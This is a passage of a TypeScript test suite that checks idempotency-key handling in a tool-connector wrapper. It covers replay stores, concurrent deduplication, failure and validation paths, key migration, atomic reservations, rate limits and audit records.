    // #given
    const entries = new Map<string, IdempotencyRecord>();
    const store: IdempotencyStore = {
      get: async (key) => entries.get(key),
      put: async (key, record) => {
        entries.set(key, record);
      },
    };
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    // #when
    const first = await run(tool, input, makeContext({ idempotencyKey: 'k1' }));
    const second = await run(
      tool,
      input,
      makeContext({ idempotencyKey: 'k1' }),
    );
    // #then
    expect(second).toEqual(first);
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('does not commit invalid output to a non-atomic replay store', async () => {
    // #given — a same-isolate custom store and a connector that violates its
    // declared output contract
    const entries = new Map<string, IdempotencyRecord>();
    const store: IdempotencyStore = {
      get: (key) => entries.get(key),
      put: vi.fn((key, record) => {
        entries.set(key, record);
      }),
    };
    const execute = vi.fn(
      async () => ({ ok: 'not-a-boolean' }) as unknown as { ok: boolean },
    );
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      inputSchema: z.object({ email: z.string() }),
      outputSchema: z.object({ ok: z.boolean() }),
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'invalid-output' });

    // #when — the same key is retried after output validation fails
    if (!tool.execute) throw new Error('tool has no execute');
    const first = await tool.execute(input, context);
    const second = await tool.execute(input, context);

    // #then — neither invalid result was made replayable
    expect(first).toMatchObject({ error: true });
    expect(second).toMatchObject({ error: true });
    expect(execute).toHaveBeenCalledTimes(2);
    expect(store.put).not.toHaveBeenCalled();
    expect(entries).toEqual(new Map());
  });

  it('does not commit a throwing validator result to a non-atomic store', async () => {
    // #given — non-atomic stores have no durable pending state, but must not
    // make a result replayable when validation itself rejects
    const store: IdempotencyStore = {
      get: () => undefined,
      put: vi.fn(),
    };
    const execute = vi.fn(async () => 'completed');
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      inputSchema: z.object({ email: z.string() }),
      outputSchema: standardStringSchema(() => {
        throw new Error('private validator failure');
      }),
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'throwing-validator' });

    // #when / #then — each call reports validation failure and none commits;
    // a non-atomic store cannot retain a cross-call pending reservation
    await expect(run(tool, input, context)).rejects.toThrow(
      'private validator failure',
    );
    await expect(run(tool, input, context)).rejects.toThrow(
      'private validator failure',
    );
    expect(execute).toHaveBeenCalledTimes(2);
    expect(store.put).not.toHaveBeenCalled();
  });

  it('deduplicates concurrent calls sharing a key', async () => {
    // #given
    let release!: () => void;
    const gate = new Promise<void>((resolve) => {
      release = resolve;
    });
    const execute = vi.fn(async () => {
      await gate;
      return { ok: true };
    });
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    });
    const context = makeContext({ idempotencyKey: 'k1' });
    // #when
    const calls = Promise.all([
      run(tool, input, context),
      run(tool, input, context),
    ]);
    release();
    // #then
    expect(await calls).toEqual([{ ok: true }, { ok: true }]);
    expect(execute).toHaveBeenCalledTimes(1);
  });

  // Legacy store whose get() is settled manually — models an async store
  // where a twin lands while the leader's round-trip is still parked.
  function deferredGetStore() {
    let settleGet!: (record: IdempotencyRecord | undefined) => void;
    let first = true;
    const store = {
      get: vi.fn(() => {
        if (!first) return undefined;
        first = false;
        return new Promise<IdempotencyRecord | undefined>((resolve) => {
          settleGet = resolve;
        });
      }),
      put: vi.fn(),
    } satisfies IdempotencyStore;
    return {
      store,
      resolveGet: (record: IdempotencyRecord | undefined) => settleGet(record),
    };
  }

  it('joins a same-isolate twin arriving during the legacy get round-trip', async () => {
    // #given
    const { store, resolveGet } = deferredGetStore();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'k1' });
    // #when — both calls reach the keyed path before get resolves
    const calls = Promise.all([
      run(tool, input, context),
      run(tool, input, context),
    ]);
    await new Promise((resolve) => setTimeout(resolve, 0));
    // #then — the twin joined the leader's placeholder instead of probing
    // the store and racing a second execution
    expect(store.get).toHaveBeenCalledTimes(1);
    resolveGet(undefined);
    expect(await calls).toEqual([{ ok: true }, { ok: true }]);
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('shares a legacy cached replay with a joined twin', async () => {
    // #given
    const audit = new AuditLogger();
    const { store, resolveGet } = deferredGetStore();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'k1' });
    // #when — the leader's get() resolves to a stored record after the
    // twin has joined
    const calls = Promise.all([
      run(tool, input, context),
      run(tool, input, context),
    ]);
    await new Promise((resolve) => setTimeout(resolve, 0));
    resolveGet({ result: { ok: 'cached' } });
    // #then — both callers get the replay, nothing executes, each call
    // audits its own replayed outcome
    expect(await calls).toEqual([{ ok: 'cached' }, { ok: 'cached' }]);
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'allowed', detail: { replayed: true, idempotencyKey: 'k1' } },
      { decision: 'allowed', detail: { replayed: true, idempotencyKey: 'k1' } },
    ]);
  });

  it('does not cache failed attempts', async () => {
    // #given
    const execute = vi
      .fn(async () => ({ ok: true }))
      .mockRejectedValueOnce(new Error('salesforce 500'));
    const audit = new AuditLogger();
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore(), audit },
    });
    // #when / #then
    await expect(
      run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).rejects.toThrow('salesforce 500');
    expect(
      await run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(2);
    expect(audit.events()).toMatchObject([
      { decision: 'error', detail: { stage: 'execute' } },
      { decision: 'allowed' },
    ]);
  });

  it('rejects both concurrent callers when the shared attempt fails', async () => {
    // #given
    const audit = new AuditLogger();
    let release!: () => void;
    const gate = new Promise<void>((resolve) => {
      release = resolve;
    });
    const execute = vi
      .fn(async () => ({ ok: true }))
      .mockImplementationOnce(async () => {
        await gate;
        throw new Error('salesforce 500');
      });
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore(), audit },
    });
    const context = makeContext({ idempotencyKey: 'k1' });
    // #when
    const first = run(tool, input, context);
    const second = run(tool, input, context);
    release();
    // #then — both reject, nothing cached, the same key retries fresh
    await expect(first).rejects.toThrow('salesforce 500');
    await expect(second).rejects.toThrow('salesforce 500');
    expect(execute).toHaveBeenCalledTimes(1);
    expect(await run(tool, input, context)).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(2);
    expect(audit.events()).toMatchObject([
      { decision: 'error', detail: { stage: 'execute', idempotencyKey: 'k1' } },
      {
        decision: 'error',
        detail: { stage: 'execute', replayed: true, idempotencyKey: 'k1' },
      },
      { decision: 'allowed', detail: { idempotencyKey: 'k1' } },
    ]);
  });

  it('delivers the result and audits when the store put fails', async () => {
    // #given
    const audit = new AuditLogger();
    const store: IdempotencyStore = {
      get: () => undefined,
      put: () => {
        throw new Error(PRIVATE_BACKEND_SENTINEL);
      },
    };
    const execute = vi.fn(async () => ({ ok: true }));
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store, audit },
    });
    // #when / #then — the side effect succeeded; failing the call would
    // invite a retry that duplicates it. The degraded replay protection is
    // visible: the same key executes again.
    expect(
      await run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).toEqual({ ok: true });
    expect(
      await run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(2);
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        reason: 'idempotency store put failed',
        detail: { stage: 'idempotency-store' },
      },
      { decision: 'allowed', detail: { idempotencyKey: 'k1' } },
      {
        decision: 'error',
        reason: 'idempotency store put failed',
        detail: { stage: 'idempotency-store' },
      },
      { decision: 'allowed', detail: { idempotencyKey: 'k1' } },
    ]);
    expect(JSON.stringify(audit.events())).not.toContain(
      PRIVATE_BACKEND_SENTINEL,
    );
  });

  it('fails closed when the store get fails', async () => {
    // #given
    const audit = new AuditLogger();
    const store: IdempotencyStore = {
      get: () => {
        throw new Error(PRIVATE_BACKEND_SENTINEL);
      },
      put: () => {},
    };
    const execute = vi.fn(async () => ({ ok: true }));
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store, audit },
    });
    // #when / #then
    await expect(
      run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).rejects.toMatchObject({
      code: 'STORE_UNAVAILABLE',
      cause: expect.objectContaining({ message: PRIVATE_BACKEND_SENTINEL }),
    });
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        reason: 'idempotency store get failed',
        detail: { stage: 'idempotency-store' },
      },
    ]);
    expect(JSON.stringify(audit.events())).not.toContain(
      PRIVATE_BACKEND_SENTINEL,
    );
  });

  it('scopes keys per connector in a shared store', async () => {
    // #given
    const store = new InMemoryIdempotencyStore();
    const makeShared = (id: string) => {
      const execute = vi.fn(async () => ({ from: id }));
      const tool = createConnector({
        id,
        description: id,
        execute,
        permissions: { sideEffect: 'write', idempotencyKey: true },
        policies: { idempotencyStore: store },
      });
      return { tool, execute };
    };
    const a = makeShared('connector.a');
    const b = makeShared('connector.b');
    const context = makeContext({ idempotencyKey: 'k1' });
    // #when / #then
    expect(await run(a.tool, {}, context)).toEqual({ from: 'connector.a' });
    expect(await run(b.tool, {}, context)).toEqual({ from: 'connector.b' });
    expect(a.execute).toHaveBeenCalledTimes(1);
    expect(b.execute).toHaveBeenCalledTimes(1);
  });

  it('denies an explicitly empty idempotency key the same as a missing one', async () => {
    // #given — key === '' must hit the same deny as an absent key
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    });
    const requestContext = new RequestContext();
    requestContext.set(IDEMPOTENCY_KEY_CONTEXT_KEY, '');
    const context = { requestContext } as unknown as ToolExecutionContext;

    // #when
    const failure = await run(tool, input, context).catch(
      (error: unknown) => error,
    );

    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('idempotency');
    expect(execute).not.toHaveBeenCalled();
  });

  it('denies an empty-string isolation scope before the store, rather than reading it as unscoped', async () => {
    // #given — '' is not an opaque non-empty string
    const get = vi.fn(() => undefined);
    const put = vi.fn();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: { get, put } },
    });
    const requestContext = new RequestContext();
    requestContext.set(IDEMPOTENCY_KEY_CONTEXT_KEY, 'k1');
    requestContext.set(ISOLATION_SCOPE_CONTEXT_KEY, '');
    const context = { requestContext } as unknown as ToolExecutionContext;

    // #when / #then
    await expect(run(tool, input, context)).rejects.toMatchObject({
      name: 'ConnectorPolicyError',
      code: 'ISOLATION_SCOPE_INVALID',
    });
    expect(get).not.toHaveBeenCalled();
    expect(execute).not.toHaveBeenCalled();
  });
});

describe('idempotency composite-key migration', () => {
  function migrationContext(
    key: string,
    isolationScope?: string,
  ): ToolExecutionContext {
    const context = makeContext({ idempotencyKey: key });
    if (isolationScope !== undefined) {
      context.requestContext?.set(ISOLATION_SCOPE_CONTEXT_KEY, isolationScope);
    }
    return context;
  }

  function migrationConnector(
    store: IdempotencyStore,
    options: { acknowledged?: boolean; execute?: () => Promise<unknown> } = {},
  ) {
    const execute = vi.fn(options.execute ?? (async () => ({ ok: true })));
    const tool = createConnectorBase({
      id: 'pay',
      description: 'Pay an invoice',
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: {
        idempotencyStore: store,
        ...(options.acknowledged
          ? { idempotencyKeyMigration: 'legacy-writers-drained' as const }
          : {}),
      },
      execute,
    });
    return { tool, execute };
  }

  it('keeps a legacy collision distinct under v2', async () => {
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {});
    try {
      const store = new InMemoryIdempotencyStore();
      const { tool, execute } = migrationConnector(store, {
        acknowledged: true,
      });

      await run(tool, {}, migrationContext('pay:invoice-1', 'tenant'));
      await run(tool, {}, migrationContext('invoice-1', 'tenant:pay'));
      await run(tool, {}, migrationContext('pay:invoice-1', 'tenant'));
      await run(tool, {}, migrationContext('invoice-1', 'tenant:pay'));

      expect(execute).toHaveBeenCalledTimes(2);
    } finally {
      warn.mockRestore();
    }
  });

  it('encodes opaque Unicode, NUL, lone-surrogate, and colon components without delimiters reappearing', async () => {
    const entries = new Map<string, IdempotencyRecord>();
    const put = vi.fn((key: string, record: IdempotencyRecord) => {
      entries.set(key, record);
    });
    const store: IdempotencyStore = {
      get: (key) => entries.get(key),
      put,
    };
    const { tool } = migrationConnector(store, { acknowledged: true });

    await run(tool, {}, migrationContext('键:\0\udc00', '租户:\0\ud800'));

    const storedKey = put.mock.calls[0]?.[0];
    expect(storedKey).toMatch(/^bw2_i_s_[0-9a-f]*_[0-9a-f]+_[0-9a-f]+$/);
    expect(storedKey).not.toContain(':');
  });

  it('replays a provably safe unscoped legacy key without rollout acknowledgement', async () => {
    const store = new InMemoryIdempotencyStore();
    store.put('pay:invoice-1', { result: { source: 'legacy' } });
    const { tool, execute } = migrationConnector(store);

    await expect(run(tool, {}, migrationContext('invoice-1'))).resolves.toEqual(
      { source: 'legacy' },
    );
    expect(execute).not.toHaveBeenCalled();
  });

  it('denies a safe pending legacy key without mutating its reservation', async () => {
    const store = new InMemoryIdempotencyStore();
    const reservation = store.reserve('pay:invoice-1');
    const { tool, execute } = migrationConnector(store);

    await expect(
      run(tool, {}, migrationContext('invoice-1')),
    ).rejects.toMatchObject({ policy: 'idempotency' });
    expect(store.inspect('pay:invoice-1')).toEqual({ state: 'pending' });
    expect(reservation.state).toBe('reserved');
    expect(execute).not.toHaveBeenCalled();
  });

  it('fails closed on an ambiguous completed legacy row even after writers are drained', async () => {
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => {});
    try {
      const store = new InMemoryIdempotencyStore();
      store.put('tenant:pay:pay:invoice-1', {
        result: { source: 'ambiguous' },
      });
      const { tool, execute } = migrationConnector(store, {
        acknowledged: true,
      });

      for (const context of [
        migrationContext('pay:invoice-1', 'tenant'),
        migrationContext('invoice-1', 'tenant:pay'),
      ]) {
        await expect(run(tool, {}, context)).rejects.toMatchObject({
          policy: 'idempotency-key-migration',
        });
      }
      expect(execute).not.toHaveBeenCalled();
    } finally {
      warn.mockRestore();
    }
  });

  it('requires the drained-writer acknowledgement before an absent legacy key can execute', async () => {
    const { tool, execute } = migrationConnector(
      new InMemoryIdempotencyStore(),
    );

    await expect(
      run(tool, {}, migrationContext('invoice-1')),
    ).rejects.toMatchObject({ policy: 'idempotency-key-migration' });
    expect(execute).not.toHaveBeenCalled();
  });

  it('rejects an atomic custom store that cannot inspect legacy pending state', () => {
    const store: AtomicIdempotencyStore = {
      get: () => undefined,
      put: () => {},
      reserve: () => ({ state: 'reserved', token: 'token' }),
      release: () => {},
    };

    expect(() => migrationConnector(store, { acknowledged: true })).toThrow(
      /must implement inspect\(\)/,
    );
  });
});

describe('atomic idempotency (reserve path)', () => {
  function spyAtomicStore() {
    const base = new InMemoryIdempotencyStore();
    return {
      get: vi.fn(base.get.bind(base)),
      put: vi.fn(base.put.bind(base)),
      reserve: vi.fn(base.reserve.bind(base)),
      release: vi.fn(base.release.bind(base)),
    };
  }

  it('claims via reserve() and finalizes with put() — get() is never consulted', async () => {
    // #given
    const store = spyAtomicStore();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    // #when
    await run(tool, input, makeContext({ idempotencyKey: 'k1' }));
    // #then
    expect(store.reserve).toHaveBeenCalledWith(
      expect.stringMatching(/^bw2_i_u_[0-9a-f]+_[0-9a-f]+$/),
    );
    expect(store.put).toHaveBeenCalledTimes(1);
    expect(store.get).not.toHaveBeenCalled();
    expect(execute).toHaveBeenCalledTimes(1);
    // the lease minted by reserve() is exactly the token handed to put()
    const reservation = store.reserve.mock.results[0]?.value as
      | IdempotencyReservation
      | undefined;
    expect(store.put.mock.calls[0]?.[2]).toBe(
      reservation?.state === 'reserved' ? reservation.token : undefined,
    );
  });

  it('denies honestly when another isolate holds the key', async () => {
    // #given — a store reporting a cross-isolate in-flight execution: a
    // promise cannot be shared across isolates, so the caller is told to
    // retry (the retry replays the winner's stored result)
    const audit = new AuditLogger();
    const store: AtomicIdempotencyStore = {
      get: () => undefined,
      put: () => {},
      reserve: () => ({ state: 'pending' }),
      release: () => {},
    };
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });
    // #when
    const failure = await run(
      tool,
      input,
      makeContext({ idempotencyKey: 'k1' }),
    ).catch((error: unknown) => error);
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('idempotency');
    expect((failure as ConnectorPolicyError).reason).toMatch(/in progress/);
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'denied', detail: { policy: 'idempotency' } },
    ]);
  });

  it('replays the reservation-carried record without executing', async () => {
    // #given
    const store: AtomicIdempotencyStore = {
      get: () => undefined,
      put: () => {},
      reserve: () => ({
        state: 'replay',
        record: { result: { ok: 'stored' } },
      }),
      release: () => {},
    };
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });
    // #when / #then
    expect(
      await run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).toEqual({ ok: 'stored' });
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'allowed', detail: { replayed: true, idempotencyKey: 'k1' } },
    ]);
  });

  it('releases the reservation when execute throws, keeping the key retryable', async () => {
    // #given
    const store = spyAtomicStore();
    const execute = vi
      .fn(async () => ({ ok: true }))
      .mockRejectedValueOnce(new Error('salesforce 500'));
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    // #when / #then — the failure releases; the retry claims fresh
    await expect(
      run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).rejects.toThrow('salesforce 500');
    expect(store.release).toHaveBeenCalledWith(
      expect.stringMatching(/^bw2_i_u_[0-9a-f]+_[0-9a-f]+$/),
      expect.any(String),
    );
    expect(
      await run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(2);
  });

  it('keeps the reservation pending when execute throws after its abort signal fired', async () => {
    // #given — a keyed connector cut by an abort signal mid-call, which may
    // already have taken effect at the provider
    const store = spyAtomicStore();
    const abort = new AbortController();
    const execute = vi
      .fn(async () => ({ ok: true }))
      .mockImplementationOnce(async () => {
        abort.abort();
        throw new Error('request aborted');
      });
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    const cut = {
      ...makeContext({ idempotencyKey: 'k1' }),
      abortSignal: abort.signal,
    };

    // #when — the cut call fails and the same key is called again
    await expect(run(tool, input, cut)).rejects.toThrow('request aborted');
    const second = await run(
      tool,
      input,
      makeContext({ idempotencyKey: 'k1' }),
    ).catch((error: unknown) => error);

    // #then — the pending reservation refuses the second call, so the effect
    // is not repeated
    expect(execute).toHaveBeenCalledTimes(1);
    expect(store.release).not.toHaveBeenCalled();
    expect(second).toBeInstanceOf(ConnectorPolicyError);
    expect((second as ConnectorPolicyError).policy).toBe('idempotency');
  });

  it('validates output before finalizing and keeps an invalid result pending', async () => {
    // #given — the connector returns a value outside its declared schema
    const audit = new AuditLogger();
    const store = spyAtomicStore();
    const execute = vi.fn(
      async () => ({ ok: 'not-a-boolean' }) as unknown as { ok: boolean },
    );
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      inputSchema: z.object({ email: z.string() }),
      outputSchema: z.object({ ok: z.boolean() }),
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'invalid-output' });

    // #when — the same key is retried after output validation fails
    if (!tool.execute) throw new Error('tool has no execute');
    const first = await tool.execute(input, context);
    const second = await tool
      .execute(input, context)
      .catch((error: unknown) => error);

    // #then — no invalid value is committed, and the pending row blocks an
    // immediate duplicate execution after the side effect may have happened
    expect(first).toMatchObject({ error: true });
    expect(second).toBeInstanceOf(ConnectorPolicyError);
    expect((second as ConnectorPolicyError).policy).toBe('idempotency');
    expect(execute).toHaveBeenCalledTimes(1);
    expect(store.put).not.toHaveBeenCalled();
    expect(store.release).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        reason: 'connector output validation failed',
        detail: {
          stage: 'output-validation',
          idempotencyKey: 'invalid-output',
        },
      },
      {
        decision: 'denied',
        detail: { policy: 'idempotency' },
      },
    ]);
  });

  it('keeps the reservation pending when the output validator throws', async () => {
    // #given — validation runs after the connector may have completed its
    // side effect, and a Standard Schema validator may reject or throw
    const audit = new AuditLogger();
    const store = spyAtomicStore();
    const execute = vi.fn(async () => 'completed');
    let validations = 0;
    const outputSchema = standardStringSchema((value) => {
      validations += 1;
      if (validations === 1) throw new Error('private validator failure');
      return { value: String(value) };
    });
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      inputSchema: z.object({ email: z.string() }),
      outputSchema,
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'throwing-validator' });

    // #when — the public Mastra boundary propagates the validator failure,
    // then an immediate retry observes the retained pending reservation
    await expect(run(tool, input, context)).rejects.toThrow(
      'private validator failure',
    );
    const second = await run(tool, input, context).catch(
      (error: unknown) => error,
    );

    // #then — the completed side effect is not immediately duplicated
    expect(second).toBeInstanceOf(ConnectorPolicyError);
    expect((second as ConnectorPolicyError).policy).toBe('idempotency');
    expect(execute).toHaveBeenCalledTimes(1);
    expect(validations).toBe(1);
    expect(store.put).not.toHaveBeenCalled();
    expect(store.release).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        reason: 'connector output validation failed',
        detail: {
          stage: 'output-validation',
          idempotencyKey: 'throwing-validator',
        },
      },
      {
        decision: 'denied',
        detail: { policy: 'idempotency' },
      },
    ]);
  });

  it('does not let a transient validation issue become a public success', async () => {
    // #given — the original validator reports issues once, then would succeed
    // if Mastra invoked it again after Breakwater retained the reservation
    const store = spyAtomicStore();
    const execute = vi.fn(async () => 'completed');
    let validations = 0;
    const outputSchema = standardStringSchema((value) => {
      validations += 1;
      return validations === 1
        ? { issues: [{ message: 'transient issue' }] }
        : { value: String(value) };
    });
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      inputSchema: z.object({ email: z.string() }),
      outputSchema,
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'issue-once' });

    // #when / #then — Mastra consumes Breakwater's captured issues without
    // rerunning the stateful validator, and the retry stays fail-closed
    const first = await run(tool, input, context);
    const second = await run(tool, input, context).catch(
      (error: unknown) => error,
    );
    expect(first).toMatchObject({
      error: true,
      validationErrors: { errors: ['transient issue'] },
    });
    expect(second).toBeInstanceOf(ConnectorPolicyError);
    expect((second as ConnectorPolicyError).policy).toBe('idempotency');
    expect(validations).toBe(1);
    expect(execute).toHaveBeenCalledTimes(1);
    expect(store.put).not.toHaveBeenCalled();
    expect(store.release).not.toHaveBeenCalled();
  });

  it('replays the exact captured transformed result without rerunning the schema', async () => {
    // #given — a stateful transform makes a second schema invocation visible
    const store = spyAtomicStore();
    const execute = vi.fn(async () => 'raw');
    let validations = 0;
    const outputSchema = standardStringSchema((value) => {
      validations += 1;
      return { value: `${String(value)}-${validations}` };
    });
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      inputSchema: z.object({ email: z.string() }),
      outputSchema,
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'transformed-replay' });

    // #when / #then — v2 stores the public result, not the raw connector
    // value; replay neither executes nor transforms it a second time
    expect(await run(tool, input, context)).toBe('raw-1');
    expect(await run(tool, input, context)).toBe('raw-1');
    expect(execute).toHaveBeenCalledTimes(1);
    expect(validations).toBe(1);
    expect(store.put).toHaveBeenCalledWith(
      expect.any(String),
      { result: 'raw-1' },
      expect.any(String),
    );
  });

  it('keeps the reservation pending for an async output validator', async () => {
    // #given — Mastra 1.50 rejects async output schemas at its public boundary
    const audit = new AuditLogger();
    const store = spyAtomicStore();
    const execute = vi.fn(async () => 'completed');
    const validate = vi.fn(async (value: unknown) => ({
      value: String(value),
    }));
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      inputSchema: z.object({ email: z.string() }),
      outputSchema: standardStringSchema(validate),
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'async-validator' });

    // #when / #then — validation mirrors that sync-only boundary before
    // any result is committed; the retained pending row blocks duplication
    await expect(run(tool, input, context)).rejects.toThrow(
      'Your schema is async, which is not supported',
    );
    const second = await run(tool, input, context).catch(
      (error: unknown) => error,
    );
    expect(second).toBeInstanceOf(ConnectorPolicyError);
    expect((second as ConnectorPolicyError).policy).toBe('idempotency');
    expect(execute).toHaveBeenCalledTimes(1);
    expect(validate).toHaveBeenCalledTimes(1);
    expect(store.put).not.toHaveBeenCalled();
    expect(store.release).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        reason: 'connector output validation failed',
        detail: {
          stage: 'output-validation',
          idempotencyKey: 'async-validator',
        },
      },
      {
        decision: 'denied',
        detail: { policy: 'idempotency' },
      },
    ]);
  });

  it('releases the reservation on a rate-limit denial', async () => {
    // #given — budget 1: the second key reserves, then the rate gate denies
    const audit = new AuditLogger();
    const store = spyAtomicStore();
    const { tool, execute } = makeConnector({
      permissions: {
        sideEffect: 'write',
        idempotencyKey: true,
        rateLimit: '1/min',
      },
      policies: {
        audit,
        idempotencyStore: store,
        rateLimitStore: new InMemoryRateLimitStore(),
      },
    });
    // #when
    await run(tool, input, makeContext({ idempotencyKey: 'k1' }));
    const failure = await run(
      tool,
      input,
      makeContext({ idempotencyKey: 'k2' }),
    ).catch((error: unknown) => error);
    // #then — the denial released k2: no budget consumed, key retryable
    expect((failure as ConnectorPolicyError).policy).toBe('rate-limit');
    expect(store.release).toHaveBeenCalledWith(
      expect.stringMatching(/^bw2_i_u_[0-9a-f]+_[0-9a-f]+$/),
      expect.any(String),
    );
    expect(execute).toHaveBeenCalledTimes(1);
    // #then — exactly two records: k1 allowed, k2 denied once — never a
    // second, false 'execute threw' record for the denial that propagated
    // out of the keyed attempt
    expect(audit.events()).toEqual([
      expect.objectContaining({
        decision: 'allowed',
        detail: expect.objectContaining({ idempotencyKey: 'k1' }),
      }),
      expect.objectContaining({
        decision: 'denied',
        detail: expect.objectContaining({ policy: 'rate-limit' }),
      }),
    ]);
  });

  it('keeps the reservation when put() fails: result delivered, duplicates blocked until the TTL', async () => {
    // #given — an atomic store whose put always fails
    const audit = new AuditLogger();
    const base = new InMemoryIdempotencyStore();
    const store = {
      get: base.get.bind(base),
      put: vi.fn(() => {
        throw new Error('d1 write failed');
      }),
      reserve: base.reserve.bind(base),
      release: vi.fn(base.release.bind(base)),
    };
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });

    // #when — the call succeeds (the side effect already happened) and the
    // reservation is NOT released...
    expect(
      await run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).toEqual({ ok: true });
    expect(store.release).not.toHaveBeenCalled();

    // #then — ...so a same-key retry is denied 'idempotency' (the pending
    // row blocks duplicates until the stale-pending TTL) without the side
    // effect ever executing twice
    const failure = await run(
      tool,
      input,
      makeContext({ idempotencyKey: 'k1' }),
    ).catch((error: unknown) => error);
    expect((failure as ConnectorPolicyError).policy).toBe('idempotency');
    expect(execute).toHaveBeenCalledTimes(1);
    expect(audit.events()).toMatchObject([
      { decision: 'error', detail: { stage: 'idempotency-store' } },
      { decision: 'allowed', detail: { idempotencyKey: 'k1' } },
      { decision: 'denied', detail: { policy: 'idempotency' } },
    ]);
  });

  it('audits a keyed rate-limit store crash exactly once and releases the reservation', async () => {
